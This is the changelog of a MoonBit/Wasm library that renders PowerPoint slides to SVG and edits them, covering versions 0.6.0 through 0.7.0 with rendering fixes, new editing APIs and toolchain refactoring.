# Changelog

## 0.7.0

EMF+ pictures are drawn, `renderSlideSvg` can return a much smaller SVG for display,
and shapes in a slide's first group can be edited. **Apps that compute the index of a
group's child themselves must change**: see below.

### Changed

- **The index of a shape inside a group is now `(parent + 1) * 1000 + child`** instead of `parent * 1000 + child` (#103). The children of a slide's first shape used to share the indices 0, 1, 2, … with the top-level shapes, so editing one changed the wrong shape, and gradients or effects with the same id could be mixed up. Apps that read `data-ooxml-shape-idx`, or use the index an editing call returns, need no change.
- `updateSlideFromSvg` returns `"ERROR:..."` for an SVG without `data-ooxml-*` attributes instead of emptying the slide.

### Added

- **`renderSlideSvg(idx, { dataAttributes: false })`** leaves out the `data-ooxml-*` attributes, for apps that only display slides (#101). Over the 108 slides of the test deck the SVG is about 80% smaller.
- **EMF+ pictures** (#100): files saved as "EMF+ only", which have no GDI version of the drawing, used to be missing. Shapes, curves, pens with dashes and arrows, solid, hatch, texture and gradient brushes, clipping, images, embedded metafiles, text, transforms and containers are drawn. Approximations: path gradients are elliptical, most of the finer hatch styles are a plain mixed color, and image attributes are ignored.

### Fixed

- **WMF pictures could use the wrong colors, pens or fonts** when the file also creates palettes, pattern brushes or regions: these now take up an object index. Filling with a pattern brush is still not supported.
- WMF text with control characters made the whole picture unreadable.

### Refactoring

- The WMF converter's repeated fill, stroke, text and bitmap code is shared, and unused MoonBit functions and constants are gone.
- Tests for the WMF records, EMF+ brushes and pixel formats, and the SVG lookup helpers.

## 0.6.11

Fidelity release. Slides that hide their master shapes, text in flipped shapes,
fonts of mixed-script text, decorated shapes on the master or in groups, and EMF
pictures now render closer to PowerPoint. The public TypeScript API is unchanged;
the SVG output changes, most visibly in `font-family` values. The Wasm is ~414 KB
(~151 KB gzipped).

### Fixed

- **Pattern fills, gradient and pattern strokes, arrowheads and effects of master and layout shapes were not drawn** (#98): the SVG referred to definitions it did not contain. Shapes inside groups lost their effects and gradient/pattern strokes the same way.
- **Tables, charts and math inside a flipped group were drawn as mirror writing** (#99). Tables and charts now stay upright, and math follows the same rules as text, including the rotation of its shape, which it used to ignore.
- **`showMasterSp="0"` was ignored.** A slide with it no longer draws the layout and master shapes, and a layout with it no longer draws the master shapes. The slide's flag survives the SVG and OOXML round-trip (`data-ooxml-show-master-sp`).
- **Text in flipped shapes was mirrored.** `flipH` now leaves text readable and `flipV` turns it by 180°. This replaces the mirroring introduced for #55. Text inside flipped groups is no longer mirrored either.
- Text of a rotated shape turns around the shape's center instead of the center of its text rectangle, which differ in triangles, arrows and shapes with uneven insets. Text on a warp path follows the shape's rotation.
- **A shape with `spAutoFit` and no text grew to the height of an empty line**, so thin bars came out thick.
- **A run's symbol, complex-script and East Asian fonts took precedence over its Latin font**, so English text could be drawn in Wingdings or in a Japanese font. `font-family` now lists the fonts by the kind of characters in the run, and text is measured with the same font.
- **EMF pictures lost or misplaced much of their content.** The converter now applies world transforms, map modes and the window/viewport mapping, clipping, saved states, and the header's frame; it also draws poly-polygons, Béziers and lines outside paths, arcs, pies, chords, rounded rectangles, dashed and wide pens, hatch and pattern brushes, aligned and rotated text, and cropped, blended or JPEG/PNG bitmaps. A damaged record is skipped instead of ending the picture. EMF+-only files still draw nothing.

### Refactoring

- **MoonBit sources and tooling brought up to moon 0.1.20261218 / moonc 1.0.0-rc3** (no behavior change: the Wasm has the same size and the same 47 exports).
  - The deprecated `link.wasm-gc.exports` list in `src/main/moon.pkg` became `#export_name` attributes next to each function, with `pkgtype(kind: "foreign_library")`. The list had started to fail `moon check --deny-warn`.
  - `moon fix` removed 293 redundant type prefixes (`@xml.XmlNode::Text(s)` → `Text(s)`); the `unnecessary_annotation` lint is now on in `moon.mod`. Anonymous functions use the arrow form.
  - CI and the pre-commit hook run `moon fmt --check` and `moon check --target all --deny-warn`; CI also fails if `pkg.generated.mbti` is out of date.

## 0.6.10

Compatibility fix. Pictures whose relationship target is written from the
package root (`/ppt/media/image1.png`) are now drawn instead of a grey
placeholder box (#93). The public TypeScript API is unchanged, and so is the SVG
output for decks with relative targets; the Wasm is ~414 KB (~150 KB gzipped).

### Fixed

- **A picture whose relationship target is written from the package root (`Target="/ppt/media/image1.png"`) drew as a grey placeholder box** (#93, #94 — thanks @darrensmithwtc). OPC allows such targets, but the image path resolver only understood `../media/…`, so the file was looked up under the wrong name; picture fills and picture bullets with such a target were dropped the same way. Absolute targets now resolve like the layout, master, theme and chart targets already did. Output for decks with relative targets is unchanged.

## 0.6.9

Compatibility release. A deck with an emoji (or any character outside the BMP)
in `ppt/presentation.xml` — such as a section name — no longer fails to load
(#88), and the Wasm now loads in browsers with WebAssembly GC but without
js-string builtins, notably Safari 18.2–26.1 (#91). MoonBit sources are brought
up to the current compiler idiom. The public TypeScript API and the SVG output
are unchanged; the Wasm is ~414 KB (~149 KB gzipped).

### Fixed

- **`loadPptx` threw `RuntimeError: unreachable` for an emoji (or any character outside the BMP) in `ppt/presentation.xml`**, e.g. a section named `TypeScript 💙 ESLint` (#88). Slide counting stepped through the XML one UTF-16 code unit at a time and unwrapped `get_char` on the second half of a surrogate pair. Every character read in the MoonBit sources now goes through `@xml.char_at`, which cannot panic, so the same failure is gone from the other byte-wise scanners too (`str_ends_with` on a path or target ending near an emoji, number-format and hex parsing, newline/space splitting, etc.). Output for decks without such characters is byte-identical.
- The MoonBit unit-test FFI stub now builds characters with `String.fromCodePoint`, like the library, instead of `String.fromCharCode` (which mangled emoji in tests only).
- **The Wasm failed to load in browsers without WebAssembly js-string builtins** — notably Safari 18.2–26.1 (iOS/macOS 18 and early 26), and Chrome/Firefox versions that have WebAssembly GC but predate the builtins. `init()` threw `Wasm init failed`. The fallback passed the string constants as nullable `WebAssembly.Global(externref)` values, which never matched the Wasm's non-null `(ref extern)` imports, and since 0.6.2 the toolchain also imports `wasm:js-string.fromCharCodeArray`, which the fallback lacked. The constants are now plain strings and `fromCharCodeArray` is stubbed (the stdlib calls it only to format a panic message just before trapping). A new test forces this path and checks its SVG is byte-identical to the builtins path. The fallback tiers are simplified to two (builtins / JS implementation): the `importedStringConstants`-only tier matched no shipping engine, and the first tier never resolved `_`.

### Refactoring

- **MoonBit sources brought up to the moon 0.1.20261104 idiom** (no behavior change — SVG and round-trip OOXML output are byte-identical to 0.6.8 across all fixture and real-world decks; test counts unchanged).
  - `PathFill`'s postfix `derive(Eq)` (deprecated, warning [0027] — the one VS Code showed) became a `#derive(Eq)` attribute; `moon build` is warning-free again.
  - 46 `if s == "a" … else if s == "b"` string-dispatch chains became `match s { "a" | "b" => … }`, with guard arms (`_ if str_starts_with(…) =>`) where a chain ended in a non-literal test (dash patterns, XML entities, URL schemes, header/footer placeholders, warp presets, preset-shadow blur…).
  - 33 counted loops became range loops: `while` loops with a trailing `i = i + 1` (including the `i = i + 1; continue` form and re-used index variables), every C-style `for i = 0; i < n; i = i + 1`, compound bounds as `0..<a.min(b)`, and `i = len // break` hacks as a real `break`.
  - The last `match … { Some(x) => …, None => () }` became `if … is Some(x)`.

## 0.6.8

Editing round-trip release. Editing a slide no longer drops its charts, resets
its shapes' ids and names (which broke animations and connectors), or loses
alt text; moving a chart, SmartArt or OLE object is exported; table row/column
edits keep merged cells consistent; and hidden shapes are no longer drawn.
Shapes gain alt text as an SVG `<title>` and `data-ooxml-nv-*` attributes, and
chart shapes carry `data-ooxml-ole` (`docs/svg-specification.md`). The public
TypeScript API is unchanged; the Wasm is ~413 KB (~149 KB gzipped).

### Added

- **Alt text.** A shape's `p:cNvPr` `descr` (or `title`) renders as an SVG `<title>` on its `<g>` — its accessible name and tooltip — and the id, name, descr and title round-trip as `data-ooxml-nv-*` (`docs/svg-specification.md`).

### Fixed

- **Hidden shapes were drawn.** A shape hidden in PowerPoint's Selection Pane (`p:cNvPr hidden="1"`) rendered like any other. It now stays in the SVG with `display="none"` (and `data-ooxml-nv-hidden`, `docs/svg-specification.md`), so it is not drawn but still round-trips and exports as hidden.
- **Adding or deleting table rows/columns broke merged cells.** The span attributes were left untouched, so an insertion inside a merged range left a hole, and deleting the row/column a merged cell was anchored on dropped the cell and its text while its covered cells stayed merged into nothing. Merged ranges now widen, shrink and move their anchor (with its content) to follow the edit; covered cells get PowerPoint's `hMerge`/`vMerge` flags.
- **Editing a slide reset every shape's id and name on export.** The serializer wrote `<p:cNvPr id="0" name=""/>` for every shape, so an edited slide lost its shape names and alt text, its animations (`p:spTgt spid`) pointed at ids that no longer existed, and connector endpoints (`stCxn`/`endCxn`) came loose. Picture hyperlinks were dropped the same way. Ids, names, descr/title and hyperlinks are now kept; added, duplicated and pasted shapes get fresh ids, and duplicate ids are renumbered on export (the first use keeps its id).
- **Editing a slide that contains a chart dropped the chart on export.** Charts (`c:chart` and Office 2016+ `cx:chart`) serialized to nothing, so after any edit to the slide — moving the chart, or changing any other shape — the exported slide, Undo/Redo and `updateSlideFromSvg` lost the chart's `p:graphicFrame`. The frame is now preserved and written back, and a chart re-renders after an SVG round-trip. Chart shapes in the SVG now carry `data-ooxml-ole` (`docs/svg-specification.md`).
- **Moving or resizing a chart, SmartArt or OLE object was not exported.** Their preserved `p:graphicFrame` was written back verbatim; its `p:xfrm` now follows the shape's current position and size.

### Changed

- Source comments trimmed to the constraints the code can't show (CLAUDE.md "Comment hygiene", after the `yxl` AGENTS.md guide): file-header essays, section banners, step narration and roadmap codes removed, and the TypeScript API's JSDoc shortened. No code or output changes.

## 0.6.7

Slide background fix release. Image backgrounds inherited from a layout or
master now render, editing such a slide no longer writes the inherited
background into the exported slide, and the SVG round-trip keeps a slide's own
gradient, image and pattern backgrounds. The `<svg>` root gains
`data-ooxml-bg-inherited` and `data-ooxml-bg-grad-*` / `-blip-*` / `-patt-*`
attributes (`docs/svg-specification.md`). The public TypeScript API is
unchanged; the Wasm stays ~400 KB (~145 KB gzipped).

### Fixed

- **Image backgrounds inherited from a layout or master rendered blank.** When a slide had no `<p:bg>` of its own, an inherited `a:blipFill` background's `r:embed` was looked up in the slide's `.rels` instead of the layout's / master's, so the image was missing (or the wrong one). The source part's relationships are now kept per slide, including for edited slides and Undo/Redo restores.
- **Exporting an edited slide baked an inherited background into the slide.** The layout's / master's background was written as the slide's own `<p:bg>` — for an image background with an `rId` from the layout's `.rels`, which does not exist in the slide's, and in every case detaching the slide from later layout/master background changes. `SlideData.bg_inherited` now marks such backgrounds; the serializer skips them, and the SVG round-trip carries the flag as `data-ooxml-bg-inherited="1"` (`docs/svg-specification.md`).
- **The SVG round-trip dropped a slide's own gradient, image and pattern backgrounds.** Only the solid color (`data-ooxml-bg`) was written to and read from the `<svg>` root, so `updateSlideFromSvg` lost any other background and the exported slide had none. The root now carries `data-ooxml-bg-grad-*` / `data-ooxml-bg-blip-*` / `data-ooxml-bg-patt-*` — the shape fill attributes with a `bg-` prefix (`docs/svg-specification.md`).
- **The SVG round-trip dropped SVG-only image fills on shapes** (`asvg:svgBlip` with no raster `r:embed`): the parser required `data-ooxml-blip-rid`. It now also accepts `data-ooxml-blip-svg-rid`.

### Changed

- Internal cleanup: slide context resolution (`.rels` → layout → master → theme) is shared by `render_slide_svg` and `restore_slide_ooxml`, and the background-presence and layout/master color-map checks are single helpers. The `data-ooxml-*` fill attributes for shapes, the slide background and text runs are emitted / parsed by shared prefix-aware helpers. No output changes beyond the fixes above.
- The MoonBit sources follow the `moon fmt` style of moon 0.1.20261023+ (`Int32`, `x~ : T = d`), and each package's `pkg.generated.mbti` is committed.

## 0.6.6

Preset geometry release: every ECMA-376 preset shape is now drawn from its
specification definition (#62), including per-path fills, shading and strokes,
and `a:custGeom` honours the same per-path attributes. Preset shapes' SVG output
changes accordingly — a preset may now render as several `<path>` elements, text
sits in each preset's text rectangle, and `data-ooxml-cust-paths` gains optional
`W` / `F` / `S` tokens (`docs/svg-specification.md`). The public API is unchanged.
The Wasm grows to ~400 KB (~145 KB gzipped). Releases are now published with npm
trusted publishing.

### Added

- **Per-path fill / stroke / coordinate space for `a:custGeom`.** Each `a:path`'s `fill` (`none`, `darken`, …), `stroke="0"` and its own `w`/`h` are now kept in `CustomGeomData.paths` (`F mode`, `S false`, `W pw ph` tokens), rendered like preset sub-paths (stroke-only lines drawn after fills, shaded overlays), and written back on export. Previously every sub-path was filled and stroked, and all used the first path's coordinate space. Existing single-path geometry is unchanged.
- **All 182 ECMA-376 preset geometries, generated from `presetShapeDefinitions.xml`.** `src/renderer/renderer_geom_presets.mbt` is now produced by `scripts/gen_preset_geom.py` instead of being hand-written; previously ~140 presets were hand-approximated and 39 were missing (rendered as a plain rectangle when used on a `p:sp`), e.g. `star7`, `dodecagon`, `chartPlus`, `swooshArrow`, `leftCircularArrow`, `pieWedge`, the arrow callouts, `bentConnector*` / `curvedConnector*`. Non-standard names still resolve (`cross`, `cylinder`, `isosTriangle`, `horzScroll`, `vertScroll`).
- **Per-path fill modes and stroke flags for presets.** `a:path fill="none"` sub-paths are stroked only (`arc`, brackets and braces, connectors, callout leader lines), `stroke="false"` ones are filled only, and `darken` / `darkenLess` / `lighten` / `lightenLess` shade the fill with a black / white overlay (`cube`, `can`, `bevel`, action-button icons, ribbons, curved arrows). Stroke-only sub-paths are drawn after the fills so `chartPlus` / `chartX` / `chartStar` keep their lines. A plain preset is still a single `<path>`.

### Changed

- **Releases use npm trusted publishing with staged publishing.** `release.yml` authenticates via OIDC instead of an `NPM_TOKEN` secret and runs `npm stage publish` (npm CLI ≥ 11.15.0); a maintainer approves each staged release with 2FA before it goes public. Provenance is attached automatically.
- **Preset text rectangles follow each preset's `a:rect`** instead of a hand-written subset (the rest used the whole shape), e.g. triangle text sits in the lower half and arrow text in the shaft. The Wasm grows ~59 KB (~17 KB gzipped) for the definition table.

### Fixed

- **Preset geometries that rendered blank or distorted** (#62). `donut`, `cloudCallout`, `star12`, `circularArrow`, `uturnArrow`, `quadArrow`, `lightningBolt`, `sun`, `moon`, `cube` and `flowChartDocument` now draw the ECMA-376 outline, and `wedgeRectCallout` attaches its tail to the edge nearest the tip instead of always the bottom. The fixes are in the guide evaluator, and apply to every preset and to `a:custGeom`:
  - a sweep over 180° (including a full 360° ellipse) is emitted as two SVG arcs — one arc whose end point equals its start point draws nothing (SVG 1.1 §F.6.2);
  - `arcTo` angles are treated as visual angles (the ray from the ellipse centre), not parametric ones, so elliptical arcs end where the spec puts them;
  - `sin` / `cos` / `tan` guides take `x angle` as in the spec (they were reversed), `+/` is implemented, and the `hc` / `vc` / `wd32` built-ins exist; an undefined guide name now evaluates to 0 instead of the digits in its name.
- The definitions of those 12 presets, plus `star16` / `star24` / `star32`, `noSmoking`, `smileyFace`, `wedgeEllipseCallout`, `mathDivide` and `flowChartConnector` / `Or` / `SummingJunction` / `MagneticTape`, are now taken verbatim from `presetShapeDefinitions.xml`, replacing hand-written approximations. A path can declare its own coordinate space (`a:path w/h`). The shapes that were invisible before because of the full-circle arc bug now render correctly.

### Refactoring

- **Guide formulas and path commands are typed** (no output change). `renderer_geom.mbt` parses formula strings into a `Formula` enum (`MulDiv`, `IfElse`, `Cos`, …, with `Operand::Lit` / `Var` operands) and compact paths into a `PathCmd` enum (`MoveTo`, `ArcTo`, …). Evaluation and rendering are exhaustive `match`es, so a missing operator or a swapped operand is a compile-time error rather than a silent 0. Preset definitions are parsed once per preset and cached, instead of being re-split on every render. `a:custGeom` keeps its string form in the data model (serializer round-trip unchanged) and is parsed at render time. The preset table moved to `renderer_geom_presets.mbt`. Verified: all 186 ECMA-376 presets and all 100 `test_features.pptx` slides render byte-identical SVG, and the Wasm imports are unchanged.
- **`renderer_geom.mbt`: `if`/`else if` string dispatch replaced by pattern matching** (no output change). `get_preset_def`, `get_preset_text_rect` and `add_text_rect_guides` `match prst` with string-literal or-patterns (`"star5" | "star6" => …`) instead of ~200-branch `prst == …` chains. `eval_formula` matches the token array (`["cos", x, ang, ..] => …`), so each operator names its operands and the arity check is part of the pattern. `render_geom_path` matches `tokens[i:]` per path command. The `;` / `=` / `|` splitting that was hand-rolled four times now goes through shared `split_on` / `split_entry` helpers, and `render_preset_geom` has a single rectangle fallback. Verified by rendering all 186 ECMA-376 presets before and after: byte-identical SVG, unchanged Wasm imports.
- **Qualified package references in black-box tests** (tests only). The current toolchain (moon 0.1.20260920) warns `test_unqualified_package` [0025] when a `*_test.mbt` file uses its own package's public API without the `@pkg.` prefix; 412 such references across `xml`, `ooxml`, `renderer`, `svg_parser` and `serializer` tests are now qualified (`render_slide_svg(...)` → `@renderer.render_slide_svg(...)`, `Color::white()` → `@ooxml.Color::white()`). `moon test` is warning-free; test count unchanged (200).
- **Comment hygiene pass** (no code change — comments only). Roadmap/phase codes (`E6.1`–`E6.6`, `E2.5`, `Phase 2`, `see TODO R1`) removed from source comments and section markers in `src/` and `lib/pptx-renderer.ts`; they only resolve against `TODO.md` and mean nothing to an outside reader. Each is replaced by what the block actually is ("History support", "Copy / paste — cross-slide", "run-box layout"). The codes stay in `TODO.md` and in this changelog, where they are a historical record.
- **`CLAUDE.md`**: added a *Comment hygiene* criterion (#6) to the refactoring checklist, a `moon check --deny-warn` entry to the commands list, and notes on `///|` block markers, verifying APIs with `moon ide doc` instead of guessing, and the fact that deprecation warnings only surface under `moon build` / `moon test`.

## 0.6.5

Maintenance release: MoonBit sources brought up to current idiomatic syntax, and
the IDE's default-target check fixed. No user-visible behavior change — the public
API, the SVG output format (`docs/svg-specification.md`) and the OOXML export are
unchanged.

### Fixes

- **`moon check` / the VSCode MoonBit extension no longer report 25 spurious errors in `src/ffi/ffi.mbt`** — the toolchain's default target is the `native` backend, where a bare `pub fn f(s : String) -> String = "pptx_ffi" "…"` declaration is interpreted as a **C** stub and `String` is not a valid C stub type (`[4042] Invalid stub type`, plus `[0055] unannotated_ffi`). The project only ever builds `wasm-gc` (release) and `js` (tests), where the declarations have always been clean. `moon.mod` now declares `preferred_target = "wasm-gc"` and `supported_targets = [ "wasm-gc", "js" ]`, so a target-less `moon check` — which is what the language server runs — checks the backend the project actually targets. (Requires a VSCode window reload to pick up.)

### Refactoring

- **MoonBit sources modernized to current idiomatic syntax** (no behavior change — SVG and OOXML output are byte-identical across all fixture and real-world decks, and the full test suite is unchanged at 200 MoonBit + 257 Node assertions).
  - **Loops**: 178 hand-rolled `let mut i = 0; while i < n { … i = i + 1 }` loops became `for x in xs` (84 sites) or range loops `for i in 0..<n` / `..<=` / `>..` / `>=..` (86 new sites, matching the style already used in `renderer_chart.mbt`). `while` count drops 269 → 91; the loops that remain are the ones that genuinely need manual control (body-local step size, `continue` that must skip the increment, or an index read after the loop).
  - **Option handling**: 106 two-armed `match opt { Some(x) => … None => () }` blocks became `if opt is Some(x) { … }`, removing a level of nesting from the OOXML parsers (`ooxml_parse.mbt`, `ooxml_theme.mbt`, `ooxml_chart.mbt`) and the placeholder-inheritance code.
  - **Emptiness checks**: all 74 remaining `.length() == 0` / `.length() > 0` comparisons became `.is_empty()` / `!….is_empty()`.
  - **Method syntax**: `Char::to_int(c)` → `c.to_int()`.
  - Net effect: ~700 fewer lines of MoonBit with the same semantics.
  - Every converted loop was machine-audited afterwards: each new range loop's bound is provably invariant for the duration of the loop (a range is evaluated once, unlike a re-checked `while` condition), and no `for x in xs` body resizes the collection it iterates. `CLAUDE.md` gains a "MoonBit loop and Option style" section recording these rules and the cases that must stay `while`.

## 0.6.4

### Bug Fixes

- **Text-run gradient/pattern fills now render visually ([#58](https://github.com/t-ujiie-g/pptx-svg/issues/58))** — a run's `a:rPr > a:gradFill` was previously approximated as a solid fill of the first gradient stop, and `a:rPr > a:pattFill` was not handled at all (the `<tspan>` inherited black). The renderer now emits a per-run `<linearGradient>`/`<radialGradient>`/`<pattern>` def (`tgrad-s{slide}-{shape}-{para}-{run}` / `tpatt-...`) in a `<defs>` block next to the shape's `<text>` and fills the tspan with `url(#...)`, matching PowerPoint. Table cell runs keep a solid-color fallback (first gradient stop for gradients, and now `fgClr` instead of black for patterns). Round-trip (`data-ooxml-tgrad-*` / `data-ooxml-tpatt-*`) is unchanged.
- **Light/dark/narrow line-pattern presets now match GDI+ hatch density** — `ltDnDiag`/`dkDnDiag`/`ltUpDiag`/`dkUpDiag` and `ltHorz`/`dkHorz`/`ltVert`/`dkVert` drew one line per 8px tile (same spacing as the plain presets), which is half of PowerPoint's density — coarse enough to make pattern-filled *text* illegible. They now draw lines 4px apart (the GDI+ "50% closer than plain" definition), `narHorz`/`narVert` draw 2px apart ("75% closer"), and plain `horz`/`vert` drop a stray half-clipped extra line at the tile edge so plain (8px) / light (4px) / narrow (2px) are properly distinct.

## 0.6.3

### Bug Fixes

- **Table row no longer overlaps the next row when its content needs more lines than the authored row height** — `<a:tr h="...">` was previously rendered as a hard, fixed height. PowerPoint instead treats it as a *minimum*: a row still grows to fit wrapped/forced-break text taller than that height. The renderer now always computes each row's required content height and uses `max(authored_h, content_h)`, so a tall cell pushes the following rows down instead of overlapping them.
- **Literal newline characters embedded inside a single `<a:t>` run now render as line breaks** — some generators (e.g. a python-pptx multi-line `text=` assignment) write a raw `\n` inside one run's text instead of separate `<a:br/>` elements. This was previously ignored by the wrap engine (treated as ordinary text), so the line wrapped at the wrong place and — compounding the row-height bug above — the row-height estimate undercounted the number of lines. `<a:t>` parsing now splits such runs on `\n`, inserting synthetic break runs (reusing the existing `<a:br/>` handling), so wrapping and row-height calculation are accurate.

## 0.6.2

### Bug Fixes

- **flipH / flipV now applied when rendering ([#55](https://github.com/t-ujiie-g/pptx-svg/issues/55))** — a shape's `<a:xfrm flipH="1"/>` / `flipV="1"` was dropped during rendering: only the `rotate()` part of the transform was emitted, so shapes and their (mirrored) text rendered un-flipped vs. PowerPoint. The renderer now emits a negative-scale mirror (`scale(-1,1)` / `scale(1,-1)`) about the shape center for autoshape geometry (rect, ellipse, preset/custom geom), images, picture borders and text, composed with any rotation as `rotate(...) <mirror>` (OOXML applies flip in the unrotated frame, then rotates). Group shapes (`p:grpSp`) are likewise mirrored about their center. Lines/connectors were already correct (they encode flip by swapping endpoints) and are unchanged.

## 0.6.1

### Features

- **SmartArt diagram rendering** — a bare `p:graphicFrame` whose `graphicData` uri is `.../diagram` (SmartArt) now renders its cached drawing instead of showing nothing. (Previously, SmartArt only rendered when wrapped in `mc:AlternateContent` — via the `mc:Fallback` shape group; a bare graphicFrame fell through to an empty shape.) The graphicFrame's `dgm:relIds/@r:dm` is followed to the diagram data part, then `dsp:dataModelExt/@relId` to the cached drawing (`ppt/drawings/drawingN.xml`); its `dsp:` shapes (which map 1:1 onto `p:` shapes — geometry, fills, line, effects, `dsp:style`/fontRef, text) are parsed into a group via `parse_diagram_drawing`. Cached drawings often omit run colors, so the text color is derived from the diagram colors part (`dgm:txLinClrLst`/`dgm:txClrLst`/`dgm:txEffectClrLst`) and applied to runs lacking an explicit color (`parse_diagram_text_color` + `apply_diagram_text_color`); text-bearing nodes with an unset `<a:bodyPr/>` anchor default to vertical center (SmartArt's default). The raw graphicFrame is preserved in `ole_xml` for round-trip export.
  - _Known limitations vs. the SmartArt spec:_ (1) rendering uses the **cached drawing** only — the layout/algorithm engine (`diagramLayout`) is not run, so a SmartArt **without** a cached drawing part renders empty; (2) the color transform is applied as a **single uniform text color** (no per-node `fillClrLst`/`linClrLst`/`txClrLst` cycling — node fills/lines are taken as baked into the cached drawing); (3) the data model (`dgm:dataModel` pt/cxn lists) is not used for re-layout/editing — the diagram is treated as a static group.

- **Date / slide-number field placeholders** — `dt` / `sldNum` placeholders backed by an `<a:fld>` field now render the live value instead of the cached literal: the slide-number field always shows the **actual** slide index (previously it showed the stale cached `<a:t>`, e.g. "1" on every slide), and the date field is filled with the current date. The date source is configurable via the new `PptxRendererOptions.currentDate` (`Date | string | () => Date | string`; default `toLocaleDateString()`) so output can be made deterministic for snapshot tests / exports. Footer (`ftr`) placeholders keep their own text, inheriting the layout/master text only when empty. New FFI `current_date`.
  - _Note:_ header/footer text uses the master/template font (commonly Calibri); when that font is not installed, the browser/host substitutes a wider fallback (Helvetica/Arial), so footer text that fits on one line in PowerPoint may wrap. This is a font-metrics limitation, not a layout bug.

- **Underline color round-trip (R1)** — underline color (`<a:uFill>` / `<a:uLn>`) is now parsed into the new `TextRun.underline_color` field, round-tripped via `data-ooxml-underline-color`, and serialized back to `<a:uFill>`, so it survives export. (The underline _style_ value `u="dbl"/wavy/…` was already preserved.)
  - _Visual limitation:_ underline **style** (double/dotted/wavy) and **color** are not drawn — browsers ignore `text-decoration-style` / `text-decoration-color` on SVG `<text>` entirely (verified in Chromium via presentation attribute, CSS property, and CSS shorthand). Rendering them requires drawing the underline as explicit `<line>`/`<path>` geometry (needs per-run box layout); tracked in TODO R1. The plain underline / strikethrough line still renders via the `text-decoration` presentation attribute.
  - Fixes a latent SVG-parser bug where `color_or_none` read the un-prefixed attribute name, so `outline-color` / 3D extrusion+contour colors / blip duotone colors were silently dropped on the SVG→model round-trip; they now round-trip correctly.

## 0.6.0

Direct-manipulation editing release: completes the **E6 editing roadmap (P1–P6)** —
Undo/Redo history, inline text editing, z-order, atomic multi-shape transform,
cross-slide copy/paste, and table editing — plus an interactive browser demo
(`web/editing.html`) exercising all of them.

### Features

- **Table editing (E6.6)** — `updateTableCellText(slideIdx, shapeIdx, row, col, text)` sets a cell's text (inheriting the cell's existing first-run formatting), and `addTableRow` / `deleteTableRow` / `addTableColumn(.., afterCol?, widthEmu?)` / `deleteTableColumn` insert/remove rows and columns (at least one row/column must remain). All undoable. New `TableCell::empty()` constructor + Wasm exports. _v1 limitation: merged cells (gridSpan/rowSpan/hMerge/vMerge) are not span-adjusted on row/column changes — editing the structure of a merged table may corrupt it._ **This completes the E6 direct-manipulation editing roadmap (P1–P6).**

- **Cross-slide shape copy/paste (E6.5)** — `getShapeSpec(slideIdx, shapeIdx)` extracts a shape as a portable, self-contained JSON spec (its OOXML fragment + any referenced images inlined as base64), and `insertShapeSpec(slideIdx, spec, dxEmu?, dyEmu?)` pastes it onto another slide, re-adding the media to the package and re-linking image relationships to fresh rIds on the target slide. Survives a clipboard round-trip; undoable. New Wasm exports `get_shape_ooxml` / `add_shape_from_ooxml`; `serialize_shape` made public and a new `parse_shapes_xml` parser added. New `base64ToBytes` util. _v1 limitation: charts (serialized out-of-band) and external OLE/SmartArt parts are not copyable; image media only is re-linked._

- **Atomic multi-shape transform (E6.4)** — `updateShapesTransform(slideIdx, items)` applies new transforms (EMU; rot in 1/60000 deg) to several shapes in one call. Every `shapeIdx` is validated *before* any change is applied, so an invalid index leaves the slide untouched (no partial application), and the whole batch is a single undo step. Returns `"OK:<count>"`. New Wasm export `update_shapes_transform`.
  - **History fix**: a failed/no-op `updateShapesTransform` no longer leaves a phantom undo step — a new guarded-checkpoint path (`commitCheckpoint`) captures the pre-edit snapshot but only commits it to the undo stack when the (atomic) operation succeeds.

- **Z-order operations (E6.3)** — `bringToFront(slideIdx, shapeIdx)` / `sendToBack(...)` / `bringForward(...)` / `sendBackward(...)` on `PptxRenderer` reorder a shape within its container (slide or group). z-order equals shape-array order (later = front-most), so these move the shape to the end / start / one step within the array. Each returns `"OK:<newShapeIdx>"` (the index changes when reordered, so the caller can re-select) and is undoable (integrated with the history). New Wasm exports `bring_to_front` / `send_to_back` / `bring_forward` / `send_backward`.

- **Inline text editing primitives (E6.2)** — three new `PptxRenderer` methods to support a PowerPoint/Google-Slides–style direct-typing experience (double-click to edit, IME input) via a `contentEditable` overlay:
  - `getTextLayout(slideIdx, shapeIdx)` → JSON text geometry in EMU: `box` + `lines` → run boxes → **per-character boxes** (for drawing carets / selection rectangles). Reuses the renderer's `wrap_paragraph` and a newly shared autofit solver, so **line and run counts always match the rendered SVG**. v1 targets horizontal LTR text (left/center/right/justify); vertical/warp/math/multi-column bodies return only the bounding box.
  - `hitTestText(slideIdx, shapeIdx, xEmu, yEmu)` → JSON `{ paraIdx, runIdx, charOffset, paraOffset }` mapping a click point to a caret insertion position.
  - `replaceTextRange(slideIdx, shapeIdx, startPara, startChar, endPara, endChar, newText)` → replace a text range (paragraph-level offsets), **preserving the formatting of boundary runs** (runs split/merge as needed). `\n` in `newText` splits into paragraphs; a range spanning paragraphs merges them. Undoable (integrated with the history below).
  - New TS types exported: `TextLayout`, `TextLine`, `TextRunBox`, `GlyphBox`, `TextHit` (and `HistoryResult`).
- **New Wasm exports** `get_text_layout` / `hit_test_text` / `replace_text_range`.

### Refactor

- **`solve_text_autofit` extracted** from `render_text` (the normAutofit shrink loop) and shared with the new `build_text_layout`, so the geometry API uses identical font scaling. Render output is unchanged (verified by the existing renderer/Node suites).
- **De-duplicated per-run font resolution** — the identical `fs_raw`/`ff` fallback logic in `wrap_paragraph`, `measure_line_width`, and `build_text_layout` is now shared helpers `run_fs_px` / `run_font_face` in `renderer_text.mbt`. Magic numbers named: `default_run_fs_hundredths` (18pt fallback), `no_wrap_width_px` (layout sentinel). Removed the unused `slide_idx` parameter from `resolve_slide_data`.
- **Inline text editing exports moved** to `src/main/main_text_edit.mbt` (from `main_edit.mbt`) for cohesion. A new "Refactoring checklist" was added to `CLAUDE.md`.
- **Guarded-history helper `runGuarded`** — the capture-then-commit-on-success pattern (used by `updateShapesTransform` and `insertShapeSpec`) is unified into one private method, so a failed/no-op edit never records a phantom undo step. Named constants for the undo depth (`DEFAULT_MAX_HISTORY`) and the rId attribute pattern (`RID_ATTR_PATTERN`, shared by `getShapeSpec`/`insertShapeSpec`); the composite shape-index radix is now `group_index_base` in `main_edit.mbt` (was a bare `1000` in `resolve_shape_location` / `duplicate_shape` / `sibling_composite_idx`).
- **Table editing split out** to `src/main/main_table_edit.mbt` (from `main_edit.mbt`) for cohesion; the insertion-index clamp shared by `add_table_row`/`add_table_column` is extracted into `clamp_insert_index`, and the 1-inch default column width is named `default_table_col_width_emu`.

